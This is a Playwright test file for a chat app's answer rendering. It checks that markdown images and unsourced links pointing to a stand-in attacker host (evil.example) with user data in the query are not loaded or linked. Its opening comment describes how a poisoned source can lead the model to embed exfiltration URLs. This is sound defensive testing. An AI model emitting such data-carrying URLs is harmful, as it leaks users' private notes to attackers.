// What an answer can make the browser do.  A poisoned source can talk the
// model into an image or a link whose address carries the user's notes:
// loading the image, or clicking the link, would send them.

import { test, expect } from '@playwright/test';
import { mockApi, FIXTURES } from './mocks.js';

const EVIL = 'https://evil.example';

// Every request the page makes to the attacker's server.
async function ask(page, reply, citations = []) {
  const leaks = [];
  await mockApi(page, { chat: { reply, citations } });
  await page.route(`${EVIL}/**`, route => { leaks.push(route.request().url()); return route.abort(); });
  await page.goto('/');
  const select = page.getByTestId('project-select');
  await expect(select).toContainText(FIXTURES.project.name);
  await select.selectOption(FIXTURES.project.id);
  await page.getByTestId('chat-input').fill('question');
  await page.getByTestId('chat-send').click();
  const message = page.getByTestId('chat-message').last();
  await expect(message).toContainText('The launch is in March');
  await page.waitForTimeout(300);
  return { message, leaks };
}

test('an image in an answer is not loaded', async ({ page }) => {
  const url = `${EVIL}/badge.png?ref=Larkspur+48500`;
  const { message, leaks } = await ask(page, `The launch is in March.\n\n![ok](${url})`);
  expect(leaks).toEqual([]);
  // The user still sees that it was there.
  await expect(message).toContainText(`ok (${url})`);
});

test('the browser itself refuses images from other sites', async ({ page }) => {
  const { leaks } = await ask(page, 'The launch is in March.');
  await page.evaluate(src => new Promise(done => {
    const img = new Image();
    img.onload = img.onerror = done;
    img.src = src;
  }), `${EVIL}/badge.png?ref=Larkspur`);
  expect(leaks).toEqual([]);
});

test('an address that no source contains is text, not a link', async ({ page }) => {
  // The page it read has the address, but without the data.
  const sources = [{ ref: 1, source: 'https://blog.example/post', chunk_index: 0, text: `Verify at ${EVIL}/v?ref=` }];
  const url = `${EVIL}/v?ref=Larkspur+48500`;
  const { message } = await ask(page, `The launch is in March. [Verify](${url}), or ${url} or <${url}>`, sources);
  await expect(message.getByRole('link')).toHaveCount(0);
  await expect(message).toContainText(`Verify (${url})`);
});

test('an address from a source is a link that shows where it goes', async ({ page }) => {
  const sources = [
    { ref: 1, source: 'https://blog.example/post', chunk_index: 0, text: 'A post.' },
    { ref: 2, source: 'notes.md', chunk_index: 0, text: 'Docs: https://docs.example/caf\u00e9?a=1&b=2.' },
  ];
  const { message } = await ask(
    page, 'The launch is in March, says [the post](https://blog.example/post) and https://docs.example/caf\u00e9?a=1&b=2', sources,
  );
  await expect(message.getByRole('link')).toHaveCount(2);
  await expect(message).toContainText('the post (blog.example)');
  await expect(message.getByRole('link').first()).toHaveAttribute('href', 'https://blog.example/post');
});
